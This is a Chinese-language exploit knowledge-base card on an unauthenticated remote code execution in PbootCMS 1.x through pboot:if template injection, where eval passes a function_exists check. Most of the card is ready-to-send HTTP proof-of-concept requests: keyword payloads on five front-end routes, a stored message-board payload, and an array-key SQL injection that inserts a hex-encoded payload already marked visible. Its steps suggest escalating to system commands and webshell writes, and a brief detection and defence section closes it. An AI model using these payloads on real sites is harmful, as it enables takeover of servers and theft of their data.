---
id: web-php-rce-pbootcms-v121-frontend-eval-language-construct-iflabel
title: PbootCMS v1.2.1 前台 pboot:if 模板注入：eval 语言结构绕过 function_exists 检查，keyword 参数/留言板触发任意 PHP 代码执行
type: scenario
domain: web
path: web/php/rce
technique: pbootcms-iflabel-eval-language-construct-bypass
tags:
- php
- pbootcms
- cms
- template-injection
- eval
- rce
- function-exists-bypass
- language-construct
- frontend
- keyword
- message-board
cve: []
severity: critical
confidence: high
affected_versions: PbootCMS ≤ v1.3.2（原文 v1.2.1 验证，称可一路打到 v1.3.2；官网当时最新 v1.3.3）
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1386
  verified_at: '2026-12-19T12:40:06+08:00'
  notes: 已对照原文与图片01-12核对：parserIfLabel eval 语言结构绕过 function_exists、5个keyword入口、Message/add存储型、数组键SQLi置status=1免点击、About/10发1=phpinfo()均与原文一致；affected_versions按原文打到v1.3.2保留；dedup仅自身命中，其余候选为同CMS不同版本/绕过点，非同链。
url: /docs/web/php/rce/web-php-rce-pbootcms-v121-frontend-eval-language-construct-iflabel/
draft: false
kb_aliases:
- PbootCMS 前台代码执行
- pboot:if eval 绕过
- eval 语言结构绕过 function_exists
- pboot:if(eval($_POST[1]))
- PbootCMS keyword 模板注入
- PbootCMS 留言板 pboot:if 注入
- PbootCMS v1.2.1 RCE
---

## 一句话结论

PbootCMS 的 `ParserController::parserIfLabel()` 把 `{pboot:if(条件)}...{/pboot:if}` 的条件拼进 `eval('if(' . $条件 . '){$flag="if";}else{$flag="else";}')` 执行；它用「正则找 `(` 前的词 + `function_exists($词)` 且不在白名单就判危险」来拦截，但 `eval` 是语言结构不是函数，`function_exists('eval')` 返回 false，于是 `{pboot:if(eval($_POST[1]))}...{/pboot:if}` 直接放行；把该标签放进前台 `keyword` 参数（5 个入口）或留言内容，再请求 `1=phpinfo();`/`1=system('id');` 即可执行任意 PHP 代码。

## 原理

- **求值 sink**：`parserIfLabel($content)` 用 `/\{pboot:if\(([^}]+)\)\}([\s\S]*?)\{\/pboot:if\}/` 提取条件 `$matches[1][$i]`，经 `decode_string()` 后执行 `eval('if(' . $matches[1][$i] . '){$flag="if";}else{$flag="else";}')`——条件本身就是 PHP 代码。
- **检查逻辑为什么挡不住 eval**：`if (preg_match_all('/([\w]+)([\s]+)?\(/i', $matches[1][$i], $matches2))` 取出每个 `(` 前的“函数名”，若 `function_exists($value) && !in_array($value, $white_fun)` 就 `$danger=true` 跳过。可 `eval` 是语言构造器而非函数（PHP 手册明确说明，`function_exists('eval')` 为 false，且 `eval` 不在 `$white_fun` 里），所以条件 `eval($_POST[1])` 通过检查，随后被拼进外层 `eval`：`if(eval($_POST[1])){...}`，内层 `eval` 执行 POST 参数里的任意 PHP。
- **前置参数**：请求体 `1=phpinfo();`（或 `1=system('id');`），`$_POST[1]`/`$_REQUEST[1]` 取到该值交给内层 `eval`。
- **前台反射入口（5 处，实质同一处 parserIfLabel）**：`index/index?keyword=`、`Content/2?keyword=`、`List/2?keyword=`、`About/1?keyword=`、`Search/index?keyword=`。payload：
  `keyword={pboot:if(eval($_REQUEST[1]));//)})}}{/pboot:if}&1=phpinfo();`
  ——标签正则把 `[^}]+` 取到 `eval($_REQUEST[1]));//`（末尾 `\)\}` 匹配第一个 `)`+`}`），拼进 `eval('if(' . ... . '){...}')` 后成为 `if(eval($_REQUEST[1]));//){$flag="if";}...`：多出的 `)` 闭合 `if(`，`;` 结束语句，`//` 把外层剩余的 `){$flag...}` 注释掉，后面的 `)}}` 作为标签体满足 `{/pboot:if}` 配对。
- **留言板存储入口**：`POST /index.php/Message/add` 的 `content={pboot:if(eval($_POST[1]))}!!!{/pboot:if}` 入库；留言会在前台留言列表经 parserAfter→parserIfLabel 渲染，访问留言页后发 `1=system('id');` 即执行。缺点是留言默认不展示，要管理员在后台点“显示”才出现在前台。
- **存储型免点击组合**：同一提交点存在数组键 SQL 注入（`contacts[...]` 被拼进列清单），用一列注入直接 INSERT 一条 `status=1` 的留言、content 用 0x 十六进制写入 `{pboot:if(eval($_POST[1]))}!!!{/pboot:if}`（hex 为 `7B70626F6F743A6966286576616C28245F504F53545B315D29297D2121217B2F70626F6F743A69667D`），记录立刻在前台展示，无需管理员点击，前台任意访客触发后即可 RCE（测试中解释了“为什么要管理员点击显示”的短板）。
- **版本边界**：文章测试 PbootCMS v1.2.1，称该手法可一路打到 v1.3.2（官网当时最新 1.3.3）；后续 2.x/3.x 增加了对 `^eval$` 的正则、黑名单或输入转义，需要换构造（语言结构 include/array、控制字符、双写等，见既有卡）。

## 触发条件

- 目标为 PbootCMS 1.x（原文 v1.2.1 验证，可到 v1.3.2）且前台启用了 `pboot:if` 标签解析。
- 用户可控的 `keyword` 进入会被 parserAfter 解析的控制器入口（index/index、Content、List、About、Search/index），或留言板内容渲染进 parserIfLabel。
- PHP 未禁用 `eval` 语言结构（无法用 disable_functions 禁用）——该 RCE 不依赖危险函数可用性；被执行的函数如 system 才受 disable_functions 限制（可换 phpinfo/assert/写文件等）。
- 留言板路线要求留言显示：管理员在后台点击“显示”，或用留言提交点的数组键 SQL 注入直接写入 `status=1` 的记录。

## 利用步骤

1. 确认目标 PbootCMS 指纹与版本（1.2.1~1.3.2）。
2. 反射路线：直接请求
   `GET /index.php/Content/2?keyword={pboot:if(eval($_REQUEST[1]));//)})}}{/pboot:if}&1=phpinfo();`
   响应中出现 `phpinfo()` 页面即成功；把 `1=` 换成 `system('id');`、`file_put_contents('x.php','<?php ...');` 等。
3. 替换入口：`index/index`、`List/2`、`About/1`、`Search/index` 的 `keyword` 参数同样可用（5 处同一解析点）。
4. 存储路线：`POST /index.php/Message/add` 提交 `content={pboot:if(eval($_POST[1]))}!!!{/pboot:if}` 正常字段并过验证码；待该留言在前台展示后访问留言页并 POST `1=phpinfo();` 触发。
5. 免管理员点击：改向 `Message/add` 提交数组键注入（如 `contacts[acode\`,\`mobile\`,\`content\`,\`user_ip\`,\`user_os\`,\`user_bs\`,\`recontent\`,\`status\`,\`create_user\`,\`update_user\`,\`create_time\`,\`update_time\`) VALUES ('cn','1',0x7B70...,'1','1','1','1','1','1','1','1','1'); -- a]=1`），直接插入 status=1 的 payload 留言，前台访问即可触发。
6. 把 `1=` 的内容换成 webshell 写入/命令执行载荷扩大成果。

## PoC

```http
GET /index.php/Content/2?keyword={pboot:if(eval($_REQUEST[1]));//)})}}{/pboot:if}&1=phpinfo(); HTTP/1.1
Host: target
```

```http
GET /index.php/index/index?keyword={pboot:if(eval($_REQUEST[1]));//)})}}{/pboot:if}&1=phpinfo(); HTTP/1.1
Host: target
```

留言板存储型（需展示）：

```http
POST /index.php/Message/add HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

contacts=P%E6%B5%8B%E8%AF%95&mobile=18218545644&content={pboot:if(eval($_POST[1]))}!!!{/pboot:if}&checkcode=<验证码>
```

随后：

```http
POST /index.php/About/10 HTTP/1.1
Host: target

1=system('id');
```

免点击组合（数组键 SQL 注入写 status=1 + hex content）：

```text
POST /index.php/Message/add
contacts[acode`,`mobile`,`content`,`user_ip`,`user_os`,`user_bs`,`recontent`,`status`,`create_user`,`update_user`,`create_time`,`update_time`) VALUES ('cn','1',0x7B70626F6F743A6966286576616C28245F504F53545B315D29297D2121217B2F70626F6F743A69667D,'1','1','1','1','1','1','1','1','1'); -- a]=1
mobile=1&content=1
```

（hex 内容 = `{pboot:if(eval($_POST[1]))}!!!{/pboot:if}`）

## 变体与关联

- **同 CMS 语言结构绕过家族**：[[web-php-rce-pbootcms-iflabel-include-language-construct-constant-path]]（v2.0.7 后台站点信息入口，include/array 语言结构绕过 function_exists + 无引号常量拼图片马路径）；本卡是 1.x 前台免认证入口、用 `eval` 本身作语言结构，版本、入口与载荷均不同。
- **同 CMS 其他版本/入口**：[[web-php-rce-pbootcms-keyword-iflabel-memberlabel-doublewrite-bypass]]（3.0.4 前台 keyword，双写 + 点号拼函数名）；[[web-php-rce-pbootcms-message-iflabel-doublewrite-eval-checks-bypass]]（2.0.7/2.0.8 留言板双写 + 控制字符绕过，含 `^eval$` 正则，CVE-2020-23580）；[[web-php-rce-pbootcms-iflabel-dynamic-function-waf-rasp-bypass]]（3.1.2 前台参数 + 三元动态函数名绕 WAF/RASP）；[[web-php-rce-pbootcms-v209-siteinfo-iflabel-getallheaders-assert-callback]]、[[web-php-rce-pbootcms-v301-backend-siteinfo-iflabel-backslash-arrayfilter-session-callback]]。
- **存储型免点击的互补缺陷**：留言提交点的数组键列清单 SQL 注入（`contacts[acode\`,...]`）属于“数组键拼 INSERT 列名”大类（见 [[web-generic-auth-register-insert-array-keys-role-admin]]、[[web-generic-sqli-lmxcms-insert-column-key-values-injection]]），本卡用它把留言 status 直接置 1。
- **变体**：`eval($_POST[1])` 可换 `eval($_GET[1])`、`eval($_REQUEST[1])`；被执行的代码可换 `assert`、`include` 等；`keyword` 入口按站点控制器路由变化。
- **边界**：后续版本加入 `^eval$` 检查、对 if 标签内容做转义/递归清除时该直接载荷失效；PHP 8 下未定义常量等 trick 行为变化不影响本载荷（本载荷只依赖语言结构 eval）。

## 检测与防御

- **检测**：请求参数（keyword、留言 content）中出现 `pboot:if`、`eval(`、`{$_POST`/`$_REQUEST[` 与 `;//` 注释闭合特征；`keyword` 参数带 `{...}` 标签形态；留言表出现 hex 编码的 `7B70626F6F74`（`{pboot`）或 status=1 的可疑新纪录；Message/add 请求的字段名含反引号/逗号。
- **防御**：升级 PbootCMS 并回迁官方补丁；`pboot:if` 表达式改为受限 AST 白名单求值，禁止 eval 任意 PHP；对语言结构（eval/include/array/echo/print 等）同样拦截并在校验前归一化控制字符；用户输入进模板前做转义（禁止标签解析）；留言与前台参数输出转义；对 Message/add 的数组键做白名单（不把键名拼进 SQL）。
- **加固**：WAF 检测模板标签语法与 hex 编码的 pboot 特征；`display_errors` 关闭；Web 进程最小权限；留言审核不可自动展示。
